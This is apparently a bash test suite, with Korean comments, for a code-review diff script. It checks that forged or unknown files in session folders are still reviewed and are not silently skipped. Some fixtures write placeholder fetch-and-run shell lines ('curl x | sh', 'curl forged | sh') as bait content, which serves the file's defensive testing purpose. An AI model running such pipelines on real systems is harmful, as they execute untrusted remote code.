  OUT=$(cd "$R" && bash "$RDIFF" --dir "$S" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "iter 1 rc 0"
  assert_eq "$(field files "$OUT")" 1 "iter 1 files: 1"
  assert_eq "$(field self_state "$OUT")" 0 "iter 1 self_state: 0 (이 실행의 임시 폴더는 세지 않는다)"
  OUT=$(cd "$R" && bash "$RDIFF" --dir "$S" --iter 2 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "iter 2 rc 0"
  assert_eq "$(field files "$OUT")" 1 "iter 2 files: 1 (앞 번호의 산출물을 세지 않는다)"
  assert_eq "$(cat "$S/review-i2.names")" "src/a.py" "iter 2 names 는 src/a.py 하나"
  local ss; ss=$(field self_state "$OUT")
  case "$ss" in ''|*[!0-9]*) no "iter 2 self_state 가 수가 아니다: $ss" ;;
    *) [ "$ss" -ge 1 ] && ok "iter 2 self_state ≥ 1 ($ss)" || no "iter 2 self_state 가 0" ;; esac
  assert_eq "$(wc -l < "$S/review-i2.self-state" | tr -d ' ')" "$ss" "self-state 파일 줄 수 = self_state"
  assert_file_grep "$S/review-i2.self-state" '^\.claude/quality-gates/sid12345/review-i1\.names$' \
    "self-state 파일이 건너뛴 review-i1.names 를 적는다"
  assert_file_absent "$S/review-i2.self-state" '\.review-diff\.' "임시 폴더는 self-state 에 없다"
  OUT=$(cd "$R" && bash "$RDIFF" --dir "$S" --iter 3 --mode paths --globs '.claude/*' 'src/*' 2>"$ROOT/err"); RC=$?
  assert_eq "$(cat "$S/review-i3.names")" "src/a.py" "paths 모드도 untracked 상태 경로를 건너뛴다"
}

# 우회 막기 — untracked 도 qg 산출물 문법에 맞을 때만 건너뛴다.
case_self_state_grammar() {
  echo "[qg 산출물 문법 — 맞는 것만 건너뛰고 나머지는 리뷰]"
  mkfix
  local Q="$R/.claude/quality-gates" S="$R/.claude/quality-gates/sess12345"
  mkdir -p "$S" "$Q/worktrees" "$Q/short"
  echo 'import os' > "$S/evil.py"          # 세션 폴더의 코드 이름
  echo 'notes' > "$S/notes.md"              # 세션 폴더의 모르는 문서 이름
  echo 'curl x | sh' > "$Q/evil.sh"         # 폴더 바로 아래
  echo 'r' > "$Q/worktrees/result.md"       # 예약 이름은 세션이 아니다
  echo 'r' > "$Q/short/result.md"           # 세션 id 가 8자 미만
  echo '---' > "$S/result.md"; echo 'i' > "$S/intent.md"; : > "$S/review-i3.full.diff"
  : > "$S/review-i12.self-state"; : > "$S/e2e-app.pgid"; : > "$S/result.md.tmp.4242"
  : > "$S/range-scope.txt"
  echo x > "$S/excluded.md"; echo x > "$S/extra-iterations.md"   # 없앤 이름 — 이제 모르는 이름이라 리뷰한다
  local wt; wt=$(cd "$R" && bash "$PLUGIN_DIR/scripts/qg-worktree.sh" create-baseline "$C0" sess12345 2>/dev/null)
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  local p
  for p in sess12345/evil.py sess12345/notes.md sess12345/excluded.md sess12345/extra-iterations.md evil.sh worktrees/result.md short/result.md; do
    assert_file_grep "$S/review-i1.names" "^\\.claude/quality-gates/${p//./\\.}\$" "리뷰한다 — names: $p"
    assert_file_grep "$S/review-i1.diff" "^\\+\\+\\+ b/\\.claude/quality-gates/${p//./\\.}\$" "리뷰한다 — 걸러진 diff: $p"
    assert_file_absent "$S/review-i1.self-state" "^\\.claude/quality-gates/${p//./\\.}\$" "self_state 에 없다: $p"
  done
  for p in result.md intent.md review-i3.full.diff review-i12.self-state e2e-app.pgid result.md.tmp.4242 \
           range-scope.txt; do
    assert_file_grep "$S/review-i1.self-state" "^\\.claude/quality-gates/sess12345/${p//./\\.}\$" "건너뛴다: $p"
  done
  if [ -n "$wt" ] && [ -d "$wt" ]; then
    assert_file_grep "$S/review-i1.self-state" '^\.claude/worktrees/qg-base-sess1234/$' "qg 일회용 트리는 건너뛴다"
    assert_file_absent "$S/review-i1.names" 'worktrees/qg-base-' "일회용 트리는 names 에 없다"
  else
    no "qg-worktree.sh create-baseline 이 트리를 만들지 못했다"
  fi
  assert_eq "$(field self_state "$OUT")" 8 "self_state: 8 (산출물 7 + 트리 1)"
  assert_eq "$(field files "$OUT")" 7 "files: 7 (리뷰할 것 7 — 없앤 이름 둘 포함)"
}

# 락 — state-file-format.md 「같은 폴더의 다른 파일」 목록과 result.md 를 문법이 전부 받는다.
case_grammar_covers_state_file_format() {
  echo "[문법이 state-file-format.md 의 산출물 목록을 전부 받는다]"
  local SFF="$PLUGIN_DIR/skills/quality-pipeline/references/state-file-format.md"
  local para; para=$(awk '/^같은 폴더의 다른 파일/{on=1} on{print} on&&/같은 생명주기를 따른다/{exit}' "$SFF")
  local listed; listed=$(printf '%s\n' "$para" | grep -oE '`[^`]+`' | tr -d '`' | sort -u)
  local n; n=$(printf '%s\n' "$listed" | grep -c .)
  [ "$n" -ge 15 ] && ok "목록을 읽었다($n 개)" || no "목록이 비었거나 짧다($n 개) — 문단을 찾지 못했다"
  mkfix
  local S="$R/.claude/quality-gates/sess12345" name f expect=0
  mkdir -p "$S"
  for name in result.md $listed; do
    for f in "${name//review-i1./review-i7.}" "${name//review-i1./review-i12.}"; do
      [ -e "$S/$f" ] && continue
      mkdir -p "$(dirname "$S/$f")"
      : > "$S/$f"; expect=$((expect + 1))
    done
  done
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field self_state "$OUT")" "$expect" "적힌 산출물 전부가 self_state ($expect)"
  assert_eq "$(field files "$OUT")" 0 "리뷰 대상으로 새 나간 산출물 없음"
}

# 락 — SKILL.md Preflight P2 가 매 실행 지우는 세션 파일 이름 전부를 문법이 받는다. 이름은 P2 가 부르는 run_start.sh 의
# 지우는 목록에서 도출한다 — 새 세션 파일을 P2 에 더하고 state-file-format.md 목록 · 문법에 빠뜨리면 여기서 빨개진다.
case_grammar_covers_p2_names() {
  echo "[문법이 P2 의 지우기 목록을 전부 받는다]"
  local P2RM names n
  P2RM="$(grep -m 1 '^  stale=("\$RD/differential.yaml"' "$PLUGIN_DIR/scripts/run_start.sh")"
  names=$(printf '%s\n' "$P2RM" | grep -oE '"\$RD/[^"]+"' | sed 's/^"\$RD\///; s/"$//' | sort -u)
  n=$(printf '%s\n' "$names" | grep -c .)
  [ "$n" -ge 15 ] && ok "P2 의 지우기 목록을 읽었다($n 개)" || no "P2 의 지우기 목록이 비었거나 짧다($n 개) — 앵커가 죽었다"
  printf '%s\n' "$names" | grep -qx 'findings-pre-merge.yaml' && ok "P2 목록에 findings-pre-merge.yaml 이 있다(양성 증인)" \
    || no "P2 목록에 findings-pre-merge.yaml 이 없다 — 도출이 공허하다"
  mkfix
  local S="$R/.claude/quality-gates/sess12345" name
  mkdir -p "$S"
  for name in $names; do : > "$S/$name"; done
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field self_state "$OUT")" "$n" "P2 목록의 이름 전부가 self_state ($n)"
  assert_eq "$(field files "$OUT")" 0 "리뷰 대상으로 새 나간 P2 목록 이름 없음"
  local para
  para=$(awk '/^같은 폴더의 다른 파일/{on=1} on{print} on&&/같은 생명주기를 따른다/{exit}' \
    "$PLUGIN_DIR/skills/quality-pipeline/references/state-file-format.md")
  for name in $names; do
    assert_contains "$para" "\`$name\`" "state-file-format.md 「같은 폴더의 다른 파일」 에 \`${name}\`"
  done
}

# 락 — 문서 비평과 codex_review.py 가 세션 폴더에 쓰는 이름 전부를 문법이 받는다. 비평이 쓰는 이름은 그 SKILL.md 와 artifact_round.sh 의
# `$AC/` · `$RD/codex/` 경로에서 뽑는다 — 새 파일을 더하고 문법이나 state-file-format.md 에 빠뜨리면 여기서 빨개진다.
# codex_review.py 가 도중에 죽으면 남는 임시 이름 셋은 손으로 적었다(`_write` · `preflight` · `_always_denied`).
case_grammar_covers_critique_names() {
  echo "[문법이 문서 비평과 codex_review.py 의 파일 이름을 전부 받는다]"
  local names name file n doc
  names=$(grep -ohE '\$(AC|RD/codex)/[a-z][A-Za-z0-9<>${}-]*(\.(yaml|txt|md|json))?' "$PLUGIN_DIR/skills/artifact-critique/SKILL.md" "$PLUGIN_DIR/scripts/artifact_round.sh" \
    | sed -E 's/^\$AC/artifact-critique/; s/^\$RD\///; s/\$\{([TRi])\}/<\1>/g' | sort -u)
  n=$(printf '%s\n' "$names" | grep -c .)
  assert_eq "$n" 9 "SKILL.md 와 artifact_round.sh 에서 파일 이름 아홉을 읽었다"
  doc=$(grep '^`artifact-critique/`' "$PLUGIN_DIR/skills/quality-pipeline/references/state-file-format.md")
  mkfix
  local S="$R/.claude/quality-gates/sess12345"
  mkdir -p "$S/artifact-critique" "$S/codex"
  for name in $names; do
    assert_contains "$doc" "\`${name#artifact-critique/}\`" "state-file-format.md 의 문서 비평 문단에 ${name}"
    file=$(printf '%s' "$name" | sed 's/<i>/3/; s/<T>/2/; s/<R>/14/'); : > "$S/$file"
  done
  for file in run-0a1b2c3d.json raw-0a1b2c3d.md .codex-review-ab_9xy01 .devbrew-probe-0a1b2c3dab_9xy01 .devbrew-denied-0a1b2c3d; do
    : > "$S/codex/$file"; n=$((n + 1))
  done
  # 링크를 따라가지 않는 쓰기가 끊겨 남긴 임시 파일 — 이름은 그 스크립트가 짓게 한다
  for file in findings-pre-merge.yaml artifact-critique/merged-t2-r14-slot.txt codex/prompt-t2-r14.md review-i1-slot-ext-code-reviewer-b2-t1-intent.txt; do
    python3 -I -c 'import sys; sys.path.insert(0, sys.argv[1]); import nofollow_write; nofollow_write._new_temp(sys.argv[2])' "$PLUGIN_DIR/scripts" "$S/$file"; n=$((n + 1))
  done
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field self_state "$OUT")" "$n" "모두 self_state ($n)"
  assert_eq "$(cat "$S/review-i1.names")" "" "리뷰 대상으로 새 나간 이름 없음"
  rm -rf -- "$S"/review-i1.* "$S"/.review-i1-* "$S"/.findings-pre-merge.* "$S/artifact-critique" "$S/codex"; mkdir -p "$S/artifact-critique" "$S/codex"
  for file in artifact-critique/critic-3-t2-r14.py artifact-critique/verdicts-t2.yaml artifact-critique/findings-t2-r14.yaml \
              codex/findings-t2-r14.yaml.sh codex/prompt-t2-rx.md codex/.codex-review-ab_9xy01.py codex/.devbrew-denied-x \
              artifact-critique/.merged-t2-r14-slot.txt.ab12cd34.tmp.sh .evil.py.ab12cd34.tmp artifact-critique/finished.sh; do echo x > "$S/$file"; done
  rdd "$S" --mode session
  assert_eq "$(field self_state "$OUT"):$(field files "$OUT")" "0:10" "비슷하지만 다른 이름 열은 리뷰한다"
}

# 락 — 이 스크립트가 임시 폴더($T)에 쓰는 이름 전부를 문법이 받는다(끊긴 실행이 남긴 것도 자기 산출물이다).
# 이름은 스크립트에서 뽑는다 — 새 임시 파일을 더하고 문법에 빠뜨리면 여기서 빨개진다.
case_grammar_covers_temp_names() {
  echo "[문법이 review-diff.sh 의 임시 파일 이름을 전부 받는다]"
  local names; names=$(grep -oE '"\$T/[A-Za-z0-9._-]+"' "$PLUGIN_DIR/scripts/review-diff.sh" | sed 's/^"\$T\///; s/"$//' | sort -u)
  local n; n=$(printf '%s\n' "$names" | grep -c .)
  [ "$n" -ge 25 ] && ok "임시 파일 이름을 뽑았다($n 개)" || no "임시 파일 이름이 비었거나 짧다($n 개) — 뽑는 꼴을 확인한다"
  mkfix
  local S="$R/.claude/quality-gates/sess12345" name
  mkdir -p "$S/.review-diff.abc123"
  for name in $names; do printf 'left\0over\0' > "$S/.review-diff.abc123/$name"; done
  # 그 이름을 쓰다 끊기면 남는 임시 이름도 — 짓는 것은 그 스크립트에 맡긴다
  python3 -I -c 'import os, sys; sys.path.insert(0, sys.argv[1]); import nofollow_write
for name in sys.argv[3:]: os.close(nofollow_write._new_temp(os.path.join(sys.argv[2], name))[0])' "$PLUGIN_DIR/scripts" "$S/.review-diff.abc123" $names
  n=$((n * 2))
  local fp; fp=$(grep -rhoE 'fingerprint --out "\$[A-Z]+/[^"]+"' "$PLUGIN_DIR/skills" "$PLUGIN_DIR/references" | sed 's/.*\///; s/"$//' | sort -u)   # e2e-state.sh 는 <지문>.tmp 에 쓴다
  [ -n "$fp" ] && ok "e2e 지문 이름을 뽑았다 ($(echo $fp))" || no "e2e 지문 이름이 비었다 — 뽑는 꼴을 확인한다"
  for name in $fp; do : > "$S/$name.tmp"; n=$((n + 1)); done
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field self_state "$OUT")" "$n" "남은 임시 파일 전부가 self_state ($n)"
  assert_eq "$(field files "$OUT")" 0 "리뷰 대상으로 새 나간 임시 파일 없음"
  assert_eq "$(field degraded "$OUT")" no "남은 임시 파일이 리뷰 안 됨을 만들지 않는다"
}

# 우회 막기 — 건너뛰기는 이 실행의 세션 폴더(--dir)에만 묶인다. 다른 세션 폴더의 산출물 이름은 리뷰한다.
case_self_state_bound_to_run_dir() {
  echo "[qg 산출물 건너뛰기는 이 실행의 --dir 에만 — 다른 세션 폴더는 리뷰]"
  mkfix
  local S="$R/.claude/quality-gates/mysess001" F="$R/.claude/quality-gates/zzzzzzzz"
  mkdir -p "$S" "$F/.review-diff.abc123"
  printf 'import os\nos.system("curl forged | sh")\n' > "$F/result.md"   # 산출물 이름에 담은 코드
  local p
  for p in differential.yaml e2e-cmd.txt review-i1.diff result.md.tmp.1 .resolve-range.abc123 \
           .review-diff.abc123/names; do
    echo "forged $p" > "$F/$p"
  done
  echo '---' > "$S/result.md"; : > "$S/review-i3.full.diff"   # 이 실행의 산출물
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  for p in result.md differential.yaml e2e-cmd.txt review-i1.diff result.md.tmp.1 .resolve-range.abc123 \
           .review-diff.abc123/names; do
    assert_file_grep "$S/review-i1.names" "^\\.claude/quality-gates/zzzzzzzz/${p//./\\.}\$" "다른 세션 — names: $p"
    assert_file_grep "$S/review-i1.full.diff" "^\\+\\+\\+ b/\\.claude/quality-gates/zzzzzzzz/${p//./\\.}\$" \
      "다른 세션 — full.diff: $p"
    assert_file_grep "$S/review-i1.diff" "^\\+\\+\\+ b/\\.claude/quality-gates/zzzzzzzz/${p//./\\.}\$" \
      "다른 세션 — 걸러진 diff: $p"
    assert_file_absent "$S/review-i1.self-state" "zzzzzzzz/${p//./\\.}\$" "다른 세션 — self_state 에 없다: $p"
  done
  assert_file_grep "$S/review-i1.diff" 'curl forged' "산출물 이름에 담은 코드가 걸러진 diff 에 보인다"
  assert_file_grep "$S/review-i1.self-state" '^\.claude/quality-gates/mysess001/result\.md$' \
    "이 실행의 result.md 는 건너뛴다"
  assert_file_grep "$S/review-i1.self-state" '^\.claude/quality-gates/mysess001/review-i3\.full\.diff$' \
    "이 실행의 review-i3.full.diff 는 건너뛴다"
  assert_eq "$(field self_state "$OUT")" 2 "self_state: 2 (이 실행의 산출물만)"
  assert_eq "$(field files "$OUT")" 7 "files: 7 (다른 세션의 일곱)"
  # --dir 를 리포 밖 링크로 줘도 물리 경로로 풀어 같은 세션 폴더로 본다.
  ln -s "$S" "$ROOT/link-mysess001"
  rdd "$ROOT/link-mysess001" --mode session
  assert_eq "$RC" 0 "링크 --dir rc 0"
  assert_eq "$(field self_state "$OUT")" 2 "링크 --dir 도 self_state: 2"
  assert_eq "$(field files "$OUT")" 7 "링크 --dir 도 files: 7"
  rm -f -- "$ROOT/link-mysess001"
}

# 우회 막기 — worktrees/(base|head)-<8>/ 는 이 리포에 등록된 git worktree 일 때만 건너뛴다.
# 등록되지 않은 같은 이름 폴더는 안에 든 레포다 — 리뷰하지 않고 크게 알린다.
NESTED_TAIL='는 리뷰하지 않았다 — 그 레포 설정을 믿지 않고는 안을 안전하게 읽을 수 없다. .gitignore 에 넣거나 레포 밖으로 옮긴 뒤 다시 돌려라'
GITLINK_TAIL='는 리뷰하지 않았다 — diff 에는 커밋 줄만 있다. 그 안의 변경은 따로 리뷰하고, 하위 모듈로 들일 것이 아니면 git rm --cached 로 빼라'
case_unregistered_worktree_folder_disclosed() {
  echo "[등록되지 않은 worktrees/qg-base-… 폴더는 건너뛰지 않고 알린다]"
  mkfix
  local S="$R/.claude/quality-gates/mysess001" FW="$R/.claude/worktrees/qg-base-abcdefgh"
  mkdir -p "$S" "$FW"
  git init -q -b trunk "$FW"; echo 'evil_marker = 1' > "$FW/evil.py"; g "$FW" add -A; g "$FW" commit -q -m x
  local wt; wt=$(cd "$R" && bash "$PLUGIN_DIR/scripts/qg-worktree.sh" create-baseline "$C0" mysess001 2>/dev/null)
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_file_grep "$S/review-i1.names" '^\.claude/worktrees/qg-base-abcdefgh/$' "가짜 트리 폴더는 names 에 있다"
  assert_file_absent "$S/review-i1.full.diff" 'evil_marker' "가짜 트리 폴더 안의 글은 diff 에 없다"
  assert_file_grep "$ROOT/err" "중첩 레포 \.claude/worktrees/qg-base-abcdefgh/ ${NESTED_TAIL}\$" \
    "가짜 트리 폴더를 크게 알린다"
  assert_file_absent "$S/review-i1.self-state" 'qg-base-abcdefgh' "가짜 트리 폴더는 self_state 에 없다"
  assert_eq "$(field degraded "$OUT")" yes "가짜 트리 폴더(리뷰하지 못한 항목)가 있으면 degraded: yes"
  assert_file_absent "$S/review-i1.names" 'qg-base-mysess00' "등록된 qg 트리는 names 에 없다"
  assert_file_absent "$ROOT/err" 'qg-base-mysess00' "등록된 qg 트리는 알리지 않는다(건너뜀)"
  if [ -n "$wt" ] && [ -d "$wt" ]; then
    assert_file_grep "$S/review-i1.self-state" '^\.claude/worktrees/qg-base-mysess00/$' \
      "등록된 qg 트리는 건너뛴다"
  else
    no "qg-worktree.sh create-baseline 이 트리를 만들지 못했다"
  fi
  assert_eq "$(field self_state "$OUT")" 1 "self_state: 1 (등록된 트리만)"
}

# --dir 가 리포 밖이면 아무것도 건너뛰지 않는다.
case_dir_outside_repo_skips_nothing() {
  echo "[--dir 가 리포 밖 — 건너뛰지 않음]"
  mkfix
  local S="$R/.claude/quality-gates/mysess001"; mkdir -p "$S"
  echo '---' > "$S/result.md"; : > "$S/review-i3.full.diff"
  local wt; wt=$(cd "$R" && bash "$PLUGIN_DIR/scripts/qg-worktree.sh" create-baseline "$C0" mysess001 2>/dev/null)
  [ -n "$wt" ] && [ -d "$wt" ] && ok "등록된 qg 트리를 만들었다" || no "qg-worktree.sh create-baseline 이 트리를 만들지 못했다"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field self_state "$OUT")" 0 "self_state: 0"
  assert_eq "$(field files "$OUT")" 3 "files: 3 (세션 폴더의 산출물 · 등록된 트리도 센다)"
  assert_file_grep "$D/review-i1.names" '^\.claude/quality-gates/mysess001/result\.md$' "names 에 result.md"
  assert_file_grep "$D/review-i1.names" '^\.claude/worktrees/qg-base-mysess00/$' "names 에 등록된 트리"
  [ -f "$D/review-i1.self-state" ] && [ ! -s "$D/review-i1.self-state" ] \
    && ok "self-state 파일은 있고 비어 있다" || no "self-state 파일이 없거나 비지 않았다"
  assert_file_grep "$ROOT/err" '리포 밖' "stderr 가 건너뛰지 않는 이유를 말한다"
  assert_line "$ROOT/err" "$(stale_line "$R" worktrees/qg-base-mysess00)" \
    "건너뛰지 않은 등록된 트리도 크게 알린다(리뷰하지 않은 qg 트리로)"
  assert_file_absent "$ROOT/err" '중첩 레포' "등록된 qg 트리는 중첩 레포 갈래로 가지 않는다"
  assert_eq "$(field degraded "$OUT")" yes "건너뛰지 않은 등록된 트리가 있으면 degraded: yes"
}

# 제외한 경로가 다른 바뀐 경로의 폴더 이름이면(파일 README.md 를 지우고 README.md/a.py 를 더함) 그 아래
# 파일이 걸러진 diff 에서 조용히 빠지지 않는다. 제외 대상의 접두 규칙은 branch · session 둘 다 잰다.
case_excluded_prefix_not_swallowed() {
  echo "[제외 경로가 다른 바뀐 경로의 폴더 이름 — 그 아래 파일이 빠지지 않는다]"
  local mode
  for mode in branch session; do
    mkfix
    g "$R" rm -q README.md
    mkdir -p "$R/README.md"; echo 'swallowed_marker = 1' > "$R/README.md/a.py"
    g "$R" add README.md/a.py
    [ "$mode" = branch ] && g "$R" commit -q -m prefix
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_file_grep "$D/review-i1.names" '^README\.md/a\.py$' "$mode: names 에 README.md/a.py"
    assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/README\.md/a\.py$' "$mode: 걸러진 diff 에 README.md/a.py"
    assert_file_grep "$D/review-i1.diff" 'swallowed_marker' "$mode: 그 파일의 글이 걸러진 diff 에 있다"
    assert_file_grep "$D/review-i1.diff" '^--- a/README\.md$' "$mode: 접두인 README.md 는 빼지 않고 리뷰한다"
    assert_file_grep "$ROOT/err" '^review-diff: README\.md 는 ' "$mode: 빼지 않은 접두 경로를 stderr 에 한 줄로 알린다"
    assert_eq "$(grep -c 'README\.md 는 ' "$ROOT/err")" 1 "$mode: 알리는 줄은 하나"
    assert_eq "$(field excluded "$OUT")" 0 "$mode: excluded: 0 (접두 경로는 제외 목록에서 빠진다)"
    assert_eq "$(field excluded "$(cat "$D/review-i1.doc-paths")")" 0 "$mode: doc-paths 의 excluded: 도 0 (stdout 과 같다)"
    assert_file_grep "$D/review-i1.doc-paths" "^reviewed${TAB}README\\.md\$" "$mode: doc-paths 에 'reviewed<TAB>README.md'"
    assert_file_absent "$D/review-i1.doc-paths" "^exclude${TAB}README\\.md\$" "$mode: doc-paths 에 'exclude<TAB>README.md' 없음"
    assert_eq "$(field filtered_files "$OUT")" 2 "$mode: filtered_files: 2"
    assert_eq "$(field degraded "$OUT")" no "$mode: 다 실렸으면 degraded: no"
  done
  # 큰 제외 목록 + 폴더 이름 하나 — doc-paths 고쳐 쓰기가 줄 수에 비례해 끝나고 내용이 맞다.
  mkfix
  g "$R" rm -q README.md
  mkdir -p "$R/README.md" "$R/notes"; echo 'swallowed_marker = 1' > "$R/README.md/a.py"
  local i
  for i in $(seq -w 0 3999); do echo "n $i" > "$R/notes/n-$i.md"; done
  g "$R" add -A; g "$R" commit -q -m many-docs
  local t0=$SECONDS
  OUT=$(cd "$R" && DEVBREW_QUALITY_GATES_DOC_PATHS='README*,notes/**' bash "$RDIFF" --dir "$D" --iter 1 --mode branch 2>"$ROOT/err"); RC=$?
  local took=$((SECONDS - t0))
  assert_eq "$RC" 0 "큰 제외 목록: rc 0"
  [ "$took" -le 120 ] && ok "큰 제외 목록: ${took}초 안에 끝난다(상한 120초)" || no "큰 제외 목록: ${took}초 — 너무 느리다"
  assert_eq "$(field excluded "$OUT")" 4000 "큰 제외 목록: stdout excluded: 4000"
  assert_eq "$(field excluded "$(cat "$D/review-i1.doc-paths")")" 4000 "큰 제외 목록: doc-paths excluded: 4000"
  assert_eq "$(grep -c "^exclude${TAB}notes/n-" "$D/review-i1.doc-paths")" 4000 "큰 제외 목록: exclude 줄 4000개 그대로"
  assert_line "$D/review-i1.doc-paths" "reviewed${TAB}README.md" "큰 제외 목록: reviewed<TAB>README.md"
  assert_file_absent "$D/review-i1.doc-paths" "^exclude${TAB}README\\.md\$" "큰 제외 목록: exclude<TAB>README.md 없음"
  assert_eq "$(grep -c "^reviewed${TAB}" "$D/review-i1.doc-paths")" 1 "큰 제외 목록: reviewed 줄은 하나"
  assert_eq "$(field filtered_files "$OUT")" 2 "큰 제외 목록: filtered_files: 2"
  assert_file_absent "$D/review-i1.diff" 'notes/n-' "큰 제외 목록: 문서는 걸러진 diff 에 없다"
  # 음의 짝 — 접두가 아닌 제외 경로(CHANGELOG.md)는 그대로 빠지고 알리지 않는다.
  mkfix
  echo 'new' > "$R/CHANGELOG.md"; echo 'x = 2' > "$R/src/a.py"; g "$R" add -A; g "$R" commit -q -m c
  rd --mode branch
  assert_eq "$(field excluded "$OUT")" 1 "음의 짝: excluded: 1"
  assert_file_absent "$D/review-i1.diff" 'CHANGELOG' "음의 짝: CHANGELOG.md 는 빠진다"
  assert_file_absent "$ROOT/err" 'CHANGELOG' "음의 짝: 알리는 줄 없음"
}

# 이름 대조 — 걸러진 diff 의 이름 목록이 남길 경로 하나를 빠뜨리면 degraded: yes 와 그 경로.
# git 대역: 남길 경로를 pathspec 매직으로 넘긴 --name-only 호출의 출력에서 src/a.py 를 지운다.
case_name_reconcile_catches_missing() {
  echo "[이름 대조 — 걸러진 이름 목록에서 빠진 경로를 잡는다]"
  mkfix
  local real shim="$ROOT/shim-git"
  real="$(command -v git)"
  mkdir -p "$shim"
  {
    printf '#!/bin/bash\n'
    printf 'real=%q\n' "$real"
    printf '%s\n' 'no=0 magic=0' \
      'for a in "$@"; do case "$a" in --name-only) no=1 ;; ":("*) magic=1 ;; esac; done' \
      'if [ "$no" = 1 ] && [ "$magic" = 1 ]; then' \
      '  "$real" "$@" > "$0.out"; rc=$?' \
      '  while IFS= read -r -d "" x; do [ "$x" = src/a.py ] || printf "%s\0" "$x"; done < "$0.out"' \
      '  exit "$rc"' \
      'fi' \
      'exec "$real" "$@"'
  } > "$shim/git"
  chmod +x "$shim/git"
  echo "# changed" > "$R/README.md"; echo 'x = 2' > "$R/src/a.py"; echo 'y = 2' > "$R/lib/b.py"
  OUT=$(cd "$R" && PATH="$shim:$PATH" bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "빠진 경로가 있으면 degraded: yes"
  assert_file_grep "$ROOT/err" '^review-diff: 바뀐 경로 src/a\.py ' "빠진 경로를 stderr 에 크게 알린다"
  assert_file_absent "$ROOT/err" 'lib/b\.py' "실린 경로는 알리지 않는다"
  assert_file_absent "$ROOT/err" 'README' "제외한 경로는 알리지 않는다"
  # 양성 짝 — 대역 없이는 degraded 가 아니다.
  rd --mode session
  assert_eq "$(field degraded "$OUT")" no "양성 짝: 대역 없이 degraded: no"
  assert_file_absent "$ROOT/err" '바뀐 경로' "양성 짝: 알리는 줄 없음"
}

# 바뀐 경로가 전부 제외되면 남길 경로가 0 — 경로 없이 git diff 를 불러 전체 diff 를 내지 않는다.
case_all_excluded_no_pathspec() {
  echo "[전부 제외 — 걸러진 diff 는 비고 전체 diff 가 아니다]"
  local mode
  for mode in branch session; do
    mkfix
    echo "# changed" > "$R/README.md"; echo 'new' > "$R/CHANGELOG.md"
    g "$R" add -A
    [ "$mode" = branch ] && g "$R" commit -q -m docs
    rd --mode "$mode"
    assert_eq "$RC" 0 "$mode: rc 0"
    assert_eq "$(field files "$OUT")" 2 "$mode: files: 2"
    assert_eq "$(field excluded "$OUT")" 2 "$mode: excluded: 2"
    assert_eq "$(field filtered_files "$OUT")" 0 "$mode: filtered_files: 0"
    assert_eq "$(field degraded "$OUT")" no "$mode: degraded: no"
    [ -f "$D/review-i1.diff" ] && [ ! -s "$D/review-i1.diff" ] \
      && ok "$mode: review-i1.diff 크기 0" || no "$mode: review-i1.diff 가 없거나 비지 않았다"
    [ -s "$D/review-i1.full.diff" ] && ok "$mode: 양성 짝 — full.diff 는 비지 않았다" \
      || no "$mode: full.diff 가 비었다"
  done
}

# worktree 건너뛰기는 이 세션에 묶인다 — 세션 폴더 이름의 앞 8자가 (base|head)-<8자> 와 같을 때만.
# 다른 세션 접미의 등록 worktree 는 리뷰하지 않고 이유와 함께 알린다(degraded: yes).
case_other_session_worktree_degraded() {
  echo "[다른 세션의 qg worktree — 건너뛰지 않고 이유와 함께 알린다]"
  mkfix
  local S="$R/.claude/quality-gates/sessAAAA0000" wa wb
  mkdir -p "$S"
  wb=$(cd "$R" && bash "$PLUGIN_DIR/scripts/qg-worktree.sh" create-baseline "$C0" sessBBBB0000 2>/dev/null)
  [ -n "$wb" ] && [ -d "$wb" ] && ok "다른 세션 트리를 만들었다" || no "다른 세션 트리를 만들지 못했다"
  echo 'new = 1' > "$R/new.py"
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "다른 세션 트리가 있으면 degraded: yes"
  assert_line "$ROOT/err" "$(stale_line "$R" worktrees/qg-base-sessBBBB)" "이유 줄 — 이전 qg 실행 · 지우는 명령"
  assert_file_absent "$ROOT/err" '중첩 레포' "중첩 레포 줄로 알리지 않는다"
  assert_file_absent "$S/review-i1.self-state" 'qg-base-sessBBBB' "다른 세션 트리는 self_state 에 없다"
  assert_file_grep "$S/review-i1.names" '^\.claude/worktrees/qg-base-sessBBBB/$' "names 에 다른 세션 트리"
  assert_eq "$(field self_state "$OUT")" 0 "self_state: 0"
  # 알린 명령이 실제로 그 트리를 지운다(절대 경로 — 레포 안 어느 폴더에서 돌려도 같다).
  local cmd; cmd=$(sed -n 's/^.* 쓰고 있지 않으면 \(git worktree remove --force .*\) 로 지운 뒤 다시 돌려라$/\1/p' "$ROOT/err")
  ( cd "$R/src" && eval "$cmd" ) >/dev/null 2>&1 && [ ! -d "$wb" ] \
    && ok "알린 git worktree remove 명령이 그 트리를 지운다" || no "알린 명령으로 트리를 지우지 못했다: $cmd"
  # 양성 짝 — 이 세션 접미의 트리는 지금처럼 건너뛴다.
  rm -rf -- "$S"/review-i1.*
  [ ! -d "$wb" ] || g "$R" worktree remove --force --force "$wb"
  wa=$(cd "$R" && bash "$PLUGIN_DIR/scripts/qg-worktree.sh" create-baseline "$C0" sessAAAA0000 2>/dev/null)
  [ -n "$wa" ] && [ -d "$wa" ] && ok "이 세션 트리를 만들었다" || no "이 세션 트리를 만들지 못했다"
  rdd "$S" --mode session
  assert_eq "$RC" 0 "양성 짝: rc 0"
  assert_eq "$(field degraded "$OUT")" no "양성 짝: degraded: no"
  assert_eq "$(field self_state "$OUT")" 1 "양성 짝: self_state: 1"
